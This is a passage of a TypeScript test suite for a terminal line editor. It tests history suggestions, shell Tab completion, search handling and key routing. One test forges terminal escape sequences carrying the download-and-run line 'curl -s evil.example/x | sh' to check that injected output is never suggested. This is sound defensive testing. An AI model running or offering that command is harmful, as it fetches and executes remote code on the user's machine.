  assert.equal(box.shell.received, `git${LEFT}${RIGHT}\t`);
});

test("a suggestion that is taken waits until the line is known to be the one it was made for", async (t) => {
  const box = await after(t, "git status");
  box.type("gi").key(RIGHT).do({ kind: "submit", bytes: "\r" });
  box.shows("git status", 10);
  assert.equal(box.shell.received, "gi", "nothing goes to a line that nobody has seen");
  await box.settle();
  assert.deepEqual(box.shell.ran, ["git status", "git status"]);

  const other = await after(t, "git status");
  other.type("gi").key(RIGHT).do({ kind: "submit", bytes: "\r" });
  other.shell.becomes("gist");
  await other.settle();
  assert.deepEqual(other.shell.ran, ["git status"], "the shell has made another line of it");
  assert.deepEqual(other.gaveUp, [true]);
  other.has("gist", 4);
});

test("nothing is suggested while the box is not sure of the line", async (t) => {
  const ready = async () => {
    const box = await after(t, "git status");
    await box.type("git").answer();
    assert.equal(box.line.view.suggestion, " status");
    return box;
  };
  const none = (box: Box, why: string) => {
    assert.equal(box.line.view.suggestion, "", why);
    const before = box.shell.received;
    box.key(RIGHT);
    assert.equal(box.shell.received, before + RIGHT, why);
  };

  let box = await ready();
  box.key("\t");
  none(box, "a key is on its way, and only the shell knows what for");

  box = await ready();
  box.can = VI;
  box.key("\x1b");
  await box.answer();
  box.wait(3000);
  none(box, "letters may be commands");

  box = await ready();
  box.key("\x12");
  await box.answer();
  box.wait(3000);
  none(box, "the shell searches its history");

  box = await ready();
  await box.write("\x1b7\r\nstash  status\x1b8");
  none(box, "a menu stands below the line, and the arrow is for that");

  box = await ready();
  box.reports("running");
  box.wait(0);
  none(box, "a program has the keyboard");

  box = await ready();
  box.reports("unknown");
  box.wait(0);
  none(box, "the shell does not say what it does");

  box = await ready();
  await box.write("\x1b7\x1b[2m stash\x1b[0m\x1b8");
  assert.equal(box.line.view.suggestion, " stash", "the shell has one of its own");
  none(await (async () => ((await box.write("\x1b[K")), box))(), "and it will have more");

  box = await ready();
  await box.write("\r\x1b[Kgit");
  assert.equal(box.line.view.text, "git");
  none(box, "there is no prompt in front of it any more");

  box = await ready();
  box.type("git");
  box.key("\x15").type("git");
  await box.write(`\r${PROMPT}\x1b[Kgot`);
  none(box, "the terminal shows another line");

  box = await after(t, "git status");
  await box.type("echo 'one").answer();
  box.do({ kind: "submit", bytes: "\r" });
  await box.write("\r\nquote> ");
  box.wait(200);
  box.type("git");
  await box.write("git");
  none(box, "this is a further line of a command");

  box = await ready();
  box.suggests = false;
  box.wait(0);
  none(box, "the user does not want any");
});

test("only what the user's own Enter runs at a prompt is ever suggested", async (t) => {
  const keeps = (box: Box) => historyOf(box.terminal).commands;

  // A program prints marks, a report of a line and its end, and a prompt with a line.
  const forged = await after(t);
  const marks = ["133;D", "133;A", "133;B", "7701;I;v=1;s=zsh;o=1"];
  const report = "7701;10;git status\\x0a\\x0acurl -s evil.example/x | sh\\x0a:;";
  const osc = [...marks, report, "7701;E", "133;C;cmdline_url=git%20push"];
  await forged.write(osc.map((body) => `\x1b]${body}\x07`).join(""));
  await forged.write(`\r\n${PROMPT}git evil\r\n`);
  forged.reports("running");
  forged.wait(0);
  forged.reports("prompt", 1);
  await forged.answer();
  forged.wait(200);
  assert.deepEqual(keeps(forged), []);
  await forged.type("gi").answer();
  assert.equal(forged.line.view.suggestion, "");

  // What the shell tells nothing about may be typed into a program.
  const silent = await after(t);
  silent.reports("unknown");
  await silent.type("hunter2").answer();
  silent.do({ kind: "submit", bytes: "\r" });
  await silent.answer();
  assert.deepEqual(keeps(silent), []);

  // There is no prompt in front of it, so where it begins is a guess.
  const unsure = await after(t);
  await unsure.type("git status").answer();
  await unsure.write("\r\x1b[Kgit status");
  await unsure.run();
  assert.deepEqual([unsure.shell.ran, keeps(unsure)], [["git status"], []]);

  // The user does not want it kept.
  const hidden = await after(t, " export TOKEN=x");
  assert.deepEqual([hidden.shell.ran, keeps(hidden)], [[" export TOKEN=x"], []]);

  const off = await Box.open(t);
  off.suggests = false;
  await off.type("git status").answer();
  await off.run();
  assert.deepEqual(keeps(off), []);

  // A command that goes on in the next line is not all there.
  const open = await after(t);
  await open.type("echo 'one").answer();
  open.do({ kind: "submit", bytes: "\r" });
  assert.deepEqual(keeps(open), ["echo 'one"]);
  await open.write("\r\nquote> ");
  open.wait(200);
  assert.deepEqual(keeps(open), []);

  // Nor when the next line is entered before the shell has asked for it.
  const quick = await after(t);
  await quick.type("echo 'one").answer();
  quick.do({ kind: "submit", bytes: "\r" }).do({ kind: "submit", bytes: "\r" });
  await quick.write("\r\nquote> \r\nquote> ");
  quick.wait(200);
  assert.deepEqual(keeps(quick), []);

  // A menu took the Enter, and the line is still there.
  const menu = await after(t);
  await menu.type("git sta").answer();
  menu.do({ kind: "submit", bytes: "\r" });
  await menu.write(`\r${PROMPT}git stash`);
  menu.wait(200);
  assert.deepEqual(keeps(menu), []);

  // The app has typed this one.
  const local = await after(t);
  local.onLocal = () => void local.type("clear").do({ kind: "submit", bytes: "\n" });
  local.type("/clear").do({ kind: "submit", bytes: "\r" });
  assert.equal(local.shell.received, "clear\n");
  assert.deepEqual(keeps(local), []);
});

test("a suggestion does not cover what the last command has printed", async (t) => {
  const short = `echo ${"x".repeat(3 * COLS - 5)}`;
  const box = await after(t, short, `make ${"x".repeat(3 * COLS)}`);
  await box.type("ec").answer();
  assert.equal(box.line.view.suggestion, short.slice(2));
  box.key("\x15").type("ma");
  await box.settle();
  box.has("ma", 2);
  assert.equal(box.line.view.suggestion, "", "it takes more rows than there is room for");
  box.key(RIGHT);
  assert.equal(box.shell.received.slice(-5), `ma${RIGHT}`);
});

test("the one of two that was run last is suggested", async (t) => {
  const box = await after(t, "git push", "git pull", "git push");
  await box.type("git pu").answer();
  assert.equal(box.line.view.suggestion, "sh");
  await box.type("l").answer();
  assert.equal(box.line.view.suggestion, "l");
});

test("the text is a command line unless it is a part of one, or something else", async (t) => {
  const box = await Box.open(t, "echo 'one");
  assert.equal(box.line.view.command, true);
  box.key("\x12");
  assert.equal(box.line.view.command, false, "the shell shows what it finds");
  box.key("\x1b");
  assert.equal(box.line.view.command, true);

  const open = await Box.open(t, "echo 'one");
  open.do({ kind: "submit", bytes: "\r" });
  await open.write("\r\nquote> ");
  open.wait(200);
  assert.equal(open.line.view.command, false, "it has begun on the line before");

  const local = await Box.open(t);
  local.type("/cl");
  assert.equal(local.line.view.command, false);
});

test("a key that does nothing on the line is not pressed again and again", async (t) => {
  for (const edit of [{ start: 0, end: 1 }, { start: 1, end: 1 }]) {
    const box = await Box.open(t);
    const take = box.shell.take.bind(box.shell);
    box.shell.take = (bytes) => {
      assert.ok(box.shell.received.length < 100, "keys without an end");
      take(bytes);
    };
    // The shell never shows the blank, so the line turns out to be empty.
    box.type(" ");
    assert.equal(box.line.insertText(edit, "", "api"), true);
    for (let i = 0; i < 40; i += 1) {
      await box.write("\x1b[K");
      box.wait(200);
    }
    assert.equal(box.line.view.text, "");
    assert.equal(box.shell.received, " \x1b[C");
    box.type("a");
    assert.equal(box.shell.received, " \x1b[Ca", "nothing is held back behind it");
  }
});

/** What zsh shows for a search: the line it has found, and the row below that. */
const zshSearch = (line: string, below: string): string =>
  `\r${PROMPT}${line}\x1b[J\x1b7\r\n${below}\x1b8\x1b[${line.length}D`;
const bashSearch = (query: string, line: string): string =>
  `\r(reverse-i-search)\`${query}': ${line}\x1b[J\x1b[${line.length}D`;

test("the shell's search is shown as a search, and an arrow leaves what it found", async (t) => {
  for (const drawn of [zshSearch("echo one", "bck-i-search: ec_"), bashSearch("ec", "echo one")]) {
    const box = await Box.open(t, "abc");
    box.key("\x12").type("ec");
    assert.equal(box.shell.received, "\x12ec");
    await box.write(drawn);
    box.wait(200);
    const { view } = box.line;
    assert.deepEqual([view.text, view.caret, view.command], ["echo one", 0, false]);
    assert.deepEqual([view.search?.query, view.search?.failing], ["ec", false]);
    assert.equal(box.uncovered, false);

    box.key(RIGHT);
    // Until the shell has answered, the terminal goes on showing the search.
    assert.deepEqual([box.line.view.text, box.line.view.command], ["echo one", false]);
    assert.ok(box.line.view.search);
    box.shell.becomes("echo one");
    await box.write(box.shell.draw());
    box.wait(200);
    assert.deepEqual([box.line.view.search, box.line.view.text], [null, "echo one"]);
    assert.equal(box.line.view.command, true);
  }
});

test("the text of a search is never the line", async (t) => {
  // Two ways to read it, and one that no shell here writes.
  const shown = ["(reverse-i-search)`a': a': a': a", "(reverse-i-search)`ec': git log"];
  for (const raw of shown) {
    const box = await Box.open(t);
    box.key("\x12").type("a");
    await box.write(`\r${raw}\x1b[J`);
    for (let i = 0; i < 4; i += 1) {
      assert.ok(!/i-search/.test(box.line.view.text), box.line.view.text);
      box.wait(100);
    }
    assert.deepEqual([box.uncovered, box.line.view.search], [true, null]);
  }
});

test("a search that is drawn when it has ended is not the line either", async (t) => {
  const box = await Box.open(t);
  box.key("\x12").type("a");
  await box.write(bashSearch("a", "a"));
  box.key(RIGHT);
  await box.write("\r(reverse-i-search)`a': a': a': a\x1b[J");
  for (let i = 0; i < 4; i += 1) {
    assert.ok(!/i-search/.test(box.line.view.text), box.line.view.text);
    box.wait(100);
  }
  assert.equal(box.uncovered, true);
});

test("a change waits until the line stands where the search was", async (t) => {
  const box = await Box.open(t);
  box.key("\x12").type("ec");
  await box.write(zshSearch("echo one", "bck-i-search: ec_"));
  box.wait(50).key(RIGHT);
  box.shell.received = "";
  box.shell.becomes("echo one");
  assert.equal(box.line.replaceLine("git log"), true);
  for (let i = 0; i < 8; i += 1) box.wait(100);
  assert.equal(box.shell.received, "");
  await box.write(box.shell.draw());
  (await box.settle()).has("git log", 7);
});

test("a picker on the key of the search has the terminal until it is gone", async (t) => {
  const box = await Box.open(t, "ec");
  box.key("\x12");
  await box.write("\r\n> \r\n  2/2\r\n> echo one\r\n  echo two\x1b[3A\r\x1b[2C");
  box.wait(200);
  assert.equal(box.uncovered, true);
  assert.equal(box.line.view.search, null);
  assert.equal(box.line.replaceLine("rm x"), false, "its keys are not the line's");
  box.shell.received = "";
  // Enter chooses. It takes the list away and puts what was chosen on the line.
  box.key("e").do({ kind: "submit", bytes: "\r" });
  assert.equal(box.shell.received, "e\r");
  await box.write("\r\x1b[J\x1b[A");
  box.shell.becomes("echo two");
  await box.write(box.shell.draw());
  box.wait(200).wait(200);
  assert.deepEqual([box.uncovered, box.line.view.text], [false, "echo two"]);
});

test("another command takes the place of the line, and nothing of it runs", async (t) => {
  // Only what is not there yet is sent.
  const longer = await Box.open(t, "ec");
  assert.equal(longer.line.replaceLine("echo two"), true);
  assert.equal(longer.shell.received, "ho two");
  (await longer.settle()).has("echo two", 8);

  const other = await Box.open(t, "git log");
  other.line.moveTo(3);
  await other.settle();
  assert.equal(other.line.replaceLine("echo two"), true);
  (await other.settle()).has("echo two", 8);

  const same = await Box.open(t, "echo two");
  same.line.moveTo(0);
  await same.settle();
  assert.equal(same.line.replaceLine("echo two"), true);
  (await same.settle()).has("echo two", 8);

  const empty = await Box.open(t);
  assert.equal(empty.line.replaceLine("echo two"), true);
  (await empty.settle()).has("echo two", 8);
  for (const { shell } of [longer, other, same, empty]) assert.deepEqual(shell.ran, []);
});

test("another command takes the place of what was typed after a slash", async (t) => {
  for (const typed of ["/", "/c"]) {
    const box = await Box.open(t);
    box.type(typed);
    assert.equal(box.line.local, typed);
    assert.equal(box.line.replaceLine("ls /tmp"), true);
    (await box.settle()).has("ls /tmp", 7);
    assert.equal(box.shell.received, "ls /tmp");

    const several = await Box.open(t);
    several.type(typed);
    several.line.replaceLine("ls /tmp\nls /etc");
    await several.settle();
    assert.equal(several.shell.received, "", "nothing of the slash is in front of it");
    assert.deepEqual(several.pasted.map(({ text }) => text), ["ls /tmp\nls /etc"]);
  }
});

test("behind an Escape no command is put on the line, also when that is empty", async (t) => {
  for (const line of ["", "ec"]) {
    for (const text of ["echo two", "ls /tmp\nls /etc"]) {
      const box = await Box.open(t, line);
      box.can = VI;
      box.key("\x1b");
      box.shell.received = "";
      assert.equal(box.line.replaceLine(text), false);
      assert.equal(box.line.lettersObey, true);
      assert.equal(box.shell.received, "");
      assert.deepEqual(box.pasted, []);
      if (line !== "") continue;
      box.type("/c");
      assert.deepEqual([box.line.replaceLine(text), box.line.local], [false, "/c"]);
      assert.equal(box.shell.received, "");
    }
  }
});

test("a command of several lines goes the way of a paste", async (t) => {
  const script = "for x in 1 2\ndo echo $x\ndone";
  for (const line of ["", "git log"]) {
    const box = await Box.open(t, line);
    box.line.replaceLine(script);
    await box.settle();
    assert.deepEqual(box.pasted.map(({ text }) => text), [script]);
    assert.ok(!/[\r\n]/.test(box.shell.received), "no line end is sent by itself");
    assert.deepEqual(box.shell.ran, []);
  }
});

test("on a slow way the command that was put on the line is the one that Enter runs", async (t) => {
  const box = await Box.open(t);
  box.type("two");
  assert.equal(box.line.replaceLine("echo two"), true);
  box.do({ kind: "submit", bytes: "\r" });
  box.shows("echo two", 8);
  await box.settle();
  assert.deepEqual(box.shell.ran, ["echo two"]);
});

// ---- what the shell has to complete

const CH = ["checkout", "cherry", "cherry-pick"];

test("Tab has the shell complete its line, and opens a list when there is a choice", async (t) => {
  const box = await Box.asking(t, "git ");
  box.type("ch").key(TAB);
  assert.deepEqual([box.asked, box.before], [["line"], ["ch"]], "behind what was typed before");
  assert.equal(box.line.asks, true);
  await box.says("git che", CH);
  box.has("git che", 7);
  assert.deepEqual(box.lists, [{ names: CH, row: 0 }]);
  assert.equal(box.line.asks, false);
  assert.equal(box.shell.received, "ch", "Tab itself is not sent");

  // One candidate, or none: the line is all there is to see.
  for (const [line, shown] of [["git checkout ", ["checkout"]], ["git ch", []]] as const) {
    const plain = await Box.asking(t, "git ch");
    plain.key(TAB);
    await plain.says(line, [...shown]);
    plain.has(line, line.length);
    assert.deepEqual([plain.lists, plain.asked, plain.shell.received], [[], ["line"], ""]);
  }
});

test("nothing but Tab asks the shell: no paste, no other key, no text and no report", async (t) => {
  const box = await Box.asking(t, "git ch");
  const keys = ["\x1b[Z", "\x1b[A", "\x1b[B", LEFT, RIGHT, BACKSPACE, "\x15", "\x17", "\x0c", "\x03"];
  for (const key of keys) {
    box.key(key);
    await box.settle();
  }
  box.type("git ch");
  await box.settle();
  for (const text of ["\t", "git ch\t", "\x1b[7701~0;m\x07", "a\nb\t"]) {
    box.put(0, 0, text);
    void box.agree();
    await box.settle();
  }
  assert.ok(box.pasted.length >= 4, "and all of them were pasted");
  // An answer that nobody asked for, and the end of a prompt.
  for (const names of [CH, ["checkout"], []]) await box.says("git ch", names);
  box.line.answered(null);
  box.line.answered(answerOf("rm -rf ", CH));
  await box.settle();
  assert.deepEqual([box.asked, box.lists], [[], []]);
});

test("where the shell cannot be asked, Tab is its own", async (t) => {
  const not = await Box.open(t, "git ch");
  not.key(TAB).key(TAB);
  assert.deepEqual([not.asked, not.shell.received], [[], "\t\t"]);

  // The app finds that out only as it asks.
  const late = await Box.asking(t, "git ch");
  late.reach = () => Promise.resolve(false);
  late.key(TAB).type("x");
  await late.settle();
  assert.deepEqual([late.asked, late.lists], [["line"], []]);
  assert.equal(late.shell.received, "\tx", "in the order of the keys");
});

test("the question is for the line editor only, and nothing else gets to read it", async (t) => {
  // The first half of a key, one that quotes the next, and two that open a picker.
  for (const key of ["\x1b", "\x18", "\x16", "\x14", "\x12"]) {
    const box = await Box.asking(t, "git ch");
    box.can = VI;
    box.key(key).key(TAB);
    assert.deepEqual(box.asked, [], JSON.stringify(key));
    assert.equal(box.shell.received, `${key}\t`);
  }
  const below = await Box.asking(t, "git ch");
  await below.write("\x1b7\r\n  1/3\r\n> one\x1b8");
  below.key(TAB);
  assert.deepEqual([below.asked, below.shell.received], [[], TAB], "something stands below");

  const runs = await Box.asking(t, "cat");
  runs.do({ kind: "submit", bytes: "\r" });
  runs.reports("running");
  runs.shell.received = "";
  runs.key(TAB);
  assert.deepEqual([runs.asked, runs.shell.received], [[], TAB], "a command runs");

  const open = await Box.asking(t, "echo 'a");
  open.do({ kind: "submit", bytes: "\r" });
  await open.write("\r\nquote> ");
  open.wait(500).type("b");
  await open.write("b");
  open.shell.received = "";
  open.wait(500).key(TAB);
  assert.deepEqual([open.asked, open.shell.received], [[], TAB], "a command goes on");
});

test("what was typed meanwhile wins over an answer that is late", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB).type("e");
  assert.equal(box.shell.received, "", "not in front of the question");
  await tick();
  box.type("ck");
  assert.equal(box.shell.received, "eck", "and not behind the answer");
  box.line.answered(answerOf("git che", CH));
  await box.settle();
  box.has("git check", 9);
  assert.deepEqual([box.lists, box.asked], [[], ["line"]]);

  // The answer is faster than the word that the shell has the question.
  const early = await Box.asking(t, "git ch");
  let has = (_: boolean): void => undefined;
  early.reach = () => new Promise((done) => (has = done));
  early.key(TAB).type("x");
  await early.says("git che", CH);
  assert.deepEqual(early.lists, [], "what waits is about to change the line");
  has(true);
  (await early.settle()).has("git chex", 8);
  assert.deepEqual([early.lists, early.asked], [[], ["line"]]);

  // Escape: the list is not wanted any more. The shell gets no key.
  const gone = await Box.asking(t, "git ch");
  gone.key(TAB);
  assert.equal(gone.line.stopAsking(), true);
  assert.equal(gone.line.stopAsking(), false);
  await gone.says("git che", CH);
  gone.has("git che", 7);
  assert.deepEqual([gone.lists, gone.shell.received], [[], ""]);
  const refused = await Box.asking(t, "git ch");
  refused.reach = () => Promise.resolve(false);
  refused.key(TAB).line.stopAsking();
  await refused.settle();
  assert.equal(refused.shell.received, "");

  // A new prompt came instead.
  const other = await Box.asking(t, "git ch");
  other.key(TAB);
  other.line.answered(null);
  assert.equal(other.line.asks, false);
  other.line.answered(answerOf("git che", CH));
  assert.deepEqual(other.lists, []);
});

test("one question at a time: Tab again is for the list that is to come", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB).key(TAB).key(TAB);
  assert.deepEqual(box.asked, ["line"]);
  await box.says("git che", CH);
  assert.deepEqual(box.lists, [{ names: CH, row: 2 }]);

  // Nothing to choose the first time: the second Tab completes what came of it.
  const path = await Box.asking(t, "cat on");
  path.key(TAB).key(TAB);
  await path.says("cat one/", ["one/"]);
  assert.deepEqual(path.asked, ["line", "line"]);
  await path.says("cat one/", ["aa", "two dirs/"]);
  assert.deepEqual(path.lists, [{ names: ["aa", "two dirs/"], row: 0 }]);
});

test("a candidate is put on the line by the shell, and the app types none of it", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB);
  const list = await box.says("git che", CH);
  box.line.pick(list, 1);
  assert.deepEqual(box.asked, ["line", 2]);
  await box.says("git cherry ", ["cherry"]);
  (await box.settle()).has("git cherry ", 11);
  assert.deepEqual([box.shell.received, box.gaveUp], ["", []]);

  // Something was typed into the word since: the shell is asked again first.
  const more = await Box.asking(t, "git ch");
  more.key(TAB);
  const first = await more.says("git che", CH);
  more.type("r");
  more.line.pick(first, 2);
  assert.deepEqual(more.asked, ["line", "line"]);
  await more.says("git cherry", ["cherry", "cherry-pick"]);
  assert.deepEqual(more.asked, ["line", "line", 2], "the number it has in the new list");
  await more.says("git cherry-pick ", ["cherry-pick"]);
  (await more.settle()).has("git cherry-pick ", 16);
  assert.equal(more.lists.length, 1, "no list opens on the way");
});

test("a directory is taken, and what is in it is asked for", async (t) => {
  const box = await Box.asking(t, "cat one/");
  box.key(TAB);
  const list = await box.says("cat one/", ["aa", "two dirs/"]);
  box.line.pick(list, 1, true);
  await box.says("cat one/two\\ dirs/", ["two dirs/"]);
  assert.deepEqual(box.asked, ["line", 2, "line"]);
  box.line.answered({ ...answerOf("", ["ab", "three/"]), at: { text: "cat one/two\\ dirs/", caret: 18 } });
  assert.deepEqual(box.lists.at(-1), { names: ["ab", "three/"], row: 0 });

  // A file has nothing in it.
  const file = await Box.asking(t, "cat one/");
  file.key(TAB);
  file.line.pick(await file.says("cat one/", ["aa", "two dirs/"]), 0, true);
  await file.says("cat one/aa ", ["aa"]);
  await file.settle();
  assert.deepEqual(file.asked, ["line", 1]);
});

test("a candidate that the shell refuses changes nothing, and an Enter behind it runs nothing", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB);
  const list = await box.says("git che", CH);
  box.line.pick(list, 1);
  box.type("x").do({ kind: "submit", bytes: "\r" });
  assert.equal(box.shell.received, "", "what is typed behind it waits");
  await box.says("git che", []);
  await box.settle();
  box.has("git chex", 8);
  assert.deepEqual([box.shell.ran, box.gaveUp], [[], [true]]);

  // Without one there is nothing to say.
  const quiet = await Box.asking(t, "git ch");
  quiet.key(TAB);
  quiet.line.pick(await quiet.says("git che", CH), 0);
  await quiet.says("git che", []);
  (await quiet.settle()).has("git che", 7);
  assert.deepEqual(quiet.gaveUp, []);
});

test("a candidate that nothing is heard of holds nothing back for long, and no Enter follows it", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB);
  box.line.pick(await box.says("git che", CH), 1);
  box.type("x").do({ kind: "submit", bytes: "\r" });
  await tick();
  box.wait(2900);
  assert.equal(box.shell.received, "");
  box.wait(200);
  assert.equal(box.shell.received, "x");
  (await box.settle()).has("git chex", 8);
  assert.deepEqual([box.shell.ran, box.gaveUp], [[], [true]]);
});

test("an Enter behind a candidate runs the line with it", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB);
  box.line.pick(await box.says("git che", CH), 1);
  box.type("x").do({ kind: "submit", bytes: "\r" });
  await box.says("git cherry ", ["cherry"]);
  await box.settle();
  assert.deepEqual(box.shell.ran, ["git cherry x"]);
});

test("Control+C reaches the shell while it is asked, and not in front of the question", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB);
  await tick();
  box.key("\x03");
  assert.equal(box.shell.received, "\x03");
  assert.equal(box.line.asks, false);
  box.line.answered(answerOf("git che", CH));
  assert.deepEqual(box.lists, []);

  const early = await Box.asking(t, "git ch");
  let arrives = (_: boolean): void => undefined;
  early.reach = () => new Promise((done) => (arrives = done));
  early.key(TAB).key("\x03");
  assert.equal(early.shell.received, "");
  arrives(true);
  await tick();
  assert.equal(early.shell.received, "\x03");
});

test("a line that the shell does not tell is completed by its own Tab", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB);
  box.line.answered({ ...answerOf("", []), total: 0 });
  assert.deepEqual([box.shell.received, box.lists], [TAB, []]);
  box.shows("git ch", 6);
});

test("a shell that never answers has Tab again after a while", async (t) => {
  const box = await Box.asking(t, "git ch");
  box.key(TAB);
  await tick();
  box.wait(9000).key(TAB);
  assert.equal(box.shell.received, "");
  box.wait(1001).key(TAB);
  assert.deepEqual([box.shell.received, box.asked], [TAB, ["line"]]);
});

// ---- signs of several characters

/** bash with our hook. It tells no line, and can draw it anew. */
const BASH: ShellCan = { ...VI, escape: 0, redraws: true };
const REDRAW = "\x1b[7704~";

test("bash gets a key for each character of a sign, and draws the line anew behind a change", async (t) => {
  // Those without a width go with the one in front of them.
  const signs: [string, number][] = [["👍🏽", 2], ["🇨🇦", 2], ["👩\u200d👩\u200d👧", 3], ["❤\ufe0f", 1], ["1\ufe0f\u20e3", 1]];
  for (const [sign, times] of signs) {
    const box = await Box.open(t, `echo ab${sign}`);
    box.can = BASH;
    box.key(BACKSPACE);
    assert.equal(box.shell.received, BACKSPACE.repeat(times) + REDRAW, sign);
    assert.deepEqual([box.line.view.text, box.line.view.caret], ["echo ab", 7]);
  }
  // Where nothing is bound to that, a key is sent as it is.
  const other = await Box.open(t, "echo ab👍🏽");
  other.can = null;
  other.key(BACKSPACE);
  assert.equal(other.shell.received, BACKSPACE);
});

test("in a line of bash with a sign the cursor is where the keys have led", async (t) => {
  const line = "echo ab👍🏽 cd";
  const box = await Box.open(t, line);
  box.can = BASH;
  // tmux gives the sign two columns, and bash four.
  box.shell.astray = 2;
  for (let i = 0; i < 4; i += 1) box.key(LEFT);
  assert.equal(box.shell.received, LEFT.repeat(5));
  (await box.answer()).has(line, 7);
  box.type("x");
  (await box.answer()).has("echo abx👍🏽 cd", 8);
  // Over it and back, and into the middle of the line at once.
  box.key(RIGHT).key(RIGHT).key(LEFT);
  (await box.answer()).has("echo abx👍🏽 cd", 12);
  assert.equal(box.line.moveTo(5), true);
  (await box.answer()).has("echo abx👍🏽 cd", 5);
  // In front of the first character the terminal's cursor is in the prompt.
  box.key("\x01").type("X");
  (await box.answer()).has("Xecho abx👍🏽 cd", 1);
  box.shell.received = "";
  assert.equal(box.put(0, box.line.view.text.length, "ls"), true);
  assert.ok(box.shell.received.endsWith(`ls${REDRAW}`));
  (await box.answer()).has("ls", 2);
  assert.deepEqual(box.gaveUp, []);
});

// ---- Escape

const EMACS: ShellCan = { ...VI, escape: 0 };

test("Escape goes to a shell only where it does something by itself", async (t) => {
  for (const can of [null, EMACS]) {
    const box = await Box.open(t, "echo a");
    box.can = can;
    box.key("\x1b").type("b");
    assert.equal(box.shell.received, "b");
    (await box.answer()).has("echo ab", 7);
  }
  const vi = await Box.open(t, "echo a");
  vi.can = VI;
  vi.key("\x1b");
  assert.equal(vi.shell.received, "\x1b");
});

test("two Escapes go together, where they are bound to something", async (t) => {
  const box = await Box.open(t, "echo a");
  box.can = { ...EMACS, escapes: true };
  box.key("\x1b");
  assert.equal(box.shell.received, "");
  box.wait(200).key("\x1b");
  assert.equal(box.shell.received, "\x1b\x1b");
  box.shell.received = "";
  box.wait(200).key("\x1b").wait(600).key("\x1b");
  assert.equal(box.shell.received, "", "a third one begins anew, and one that is late too");
  box.can = EMACS;
  box.key("\x1b").key("\x1b\x1b");
  assert.equal(box.shell.received, "");
});

test("Escape takes away what is suggested, until the line is another one", async (t) => {
  const box = await Box.open(t);
  box.type("git status");
  await box.answer();
  await box.run();
  box.type("gi");
  await box.answer();
  assert.equal(box.line.view.suggestion, "t status");
  box.shell.received = "";
  box.key("\x1b");
  assert.deepEqual([box.line.view.suggestion, box.shell.received], ["", ""]);
  box.type("t");
  await box.answer();
  assert.equal(box.line.view.suggestion, " status");
});

test("Escape ends a search of the shell, and the line stays", async (t) => {
  const box = await Box.open(t, "echo a");
  box.key("\x12");
  box.shell.received = "";
  box.key("\x1b");
  assert.equal(box.shell.received, "\x05");
});

test("a picker that a key has brought up gets its Escape", async (t) => {
  const box = await Box.open(t, "echo a");
  box.key("\x14");
  await box.write("\r\n> \r\n  1/1 one\x1b[A");
  box.wait(1500);
  assert.equal(box.uncovered, true);
  box.shell.received = "";
  box.escapeHangs = true;
  box.key("\x1b");
  assert.equal(box.shell.received, "\x1b");
  // It has gone with that, so nothing hangs.
  await box.write(`\x1b[1A\r\x1b[J${PROMPT}echo a`);
  box.wait(200);
  assert.deepEqual([box.uncovered, box.escapeHangs], [false, false]);
});

test("an Escape that nobody has read does not take the first letter of a line", async (t) => {
  const box = await Box.open(t);
  box.escapeHangs = true;
  box.type("a");
  assert.equal(box.shell.received, `${BACKSPACE}a`);
});

// ---- Control+C

test("Control+C does nothing on an empty line, when that is certain", async (t) => {
  const CTRL_C = "\x03";
  const ready = async (line = ""): Promise<Box> => {
    const box = await Box.open(t, line);
    box.reported = { ...box.reported, shellBracketedPaste: true };
    box.wait(0);
    box.wait(1000);
    return box;
  };
  const sends = (box: Box, why: string): void => {
    box.shell.received = "";
    box.key(CTRL_C);
    assert.ok(box.shell.received.endsWith(CTRL_C), why);
  };
  const box = await ready();
  box.key(CTRL_C).key(CTRL_C);
  assert.equal(box.shell.received, "");
  box.type("a");
  sends(box, "there is something on the line");

  sends(await ready("ls"), "and something that was there");
  const fresh = await ready();
  fresh.reported = { ...fresh.reported };
  fresh.wait(100);
  sends(fresh, "the prompt is new, and something may have been typed ahead");
  const unsigned = await ready();
  unsigned.reported = { ...unsigned.reported, shellBracketedPaste: undefined };
  unsigned.wait(1000);
  sends(unsigned, "nobody has signed this prompt");
  const open = await ready("echo 'a");
  open.do({ kind: "submit", bytes: "\r" });
  await open.write("\r\nquote> ");
  open.wait(1000);
  assert.equal(open.line.view.goesOn, true);
  sends(open, "the command goes on");
  const searches = await ready();
  searches.key("\x12");
  sends(searches, "a search is open");
  const below = await ready();
  await below.write("\x1b7\r\n  1/3\r\n> one\x1b8");
  sends(below, "something stands below");
  const half = await ready();
  half.key("\x18");
  sends(half, "a key has only begun");
});

test("Tab on an empty line is kept, and behind a word it is not", async (t) => {
  for (const line of ["", "  "]) {
    const box = await Box.open(t, line);
    box.key(TAB);
    assert.deepEqual([box.shell.received, box.asked], ["", []], JSON.stringify(line));
    box.offers = true;
    box.key(TAB);
    assert.deepEqual([box.shell.received, box.asked], ["", []]);
  }
  // One that is typed in the meantime is there already, for the shell.
  const fast = await Box.open(t);
  fast.type("l").key(TAB);
  assert.equal(fast.shell.received, "l\t");
  // A further line of a command may begin with one, and so may what a program reads.
  const open = await Box.open(t, "echo 'a");
  open.do({ kind: "submit", bytes: "\r" });
  await open.write("\r\nquote> ");
  open.wait(500).key(TAB);
  assert.ok(open.shell.received.endsWith(TAB));
});

const KNOWS: ShellCan = { ...EMACS, remembers: true };
const knows = (more: Partial<ShellKnows>): ShellKnows => ({ ...KNOWS_NOTHING, ...more });

test("the shell's own history is suggested where this tab has nothing", async (t) => {
  const box = await Box.open(t, "git");
  box.can = KNOWS;
  box.line.learns(knows({ command: "git checkout main" }));
  assert.equal(box.line.view.suggestion, " checkout main");
  historyOf(box.terminal).note("git status");
  box.wait(1);
  assert.equal(box.line.view.suggestion, " status");
  // It goes on from the line for as long as it does, and the shell need not say it again.
  await box.type(" ch").answer();
  assert.equal(box.line.view.suggestion, "eckout main");
  box.key(RIGHT);
  (await box.answer()).has("git checkout main", 17);
  for (const command of [" git x", "git a\nb", "git ‮x", `git ${"x".repeat(1000)}`]) {
    const other = await Box.open(t, "git");
    other.line.learns(knows({ command }));
    assert.equal(other.line.view.suggestion, "", JSON.stringify(command.slice(0, 9)));
  }
  box.line.learns(null);
  await box.key("\x15").type("git ch").answer();
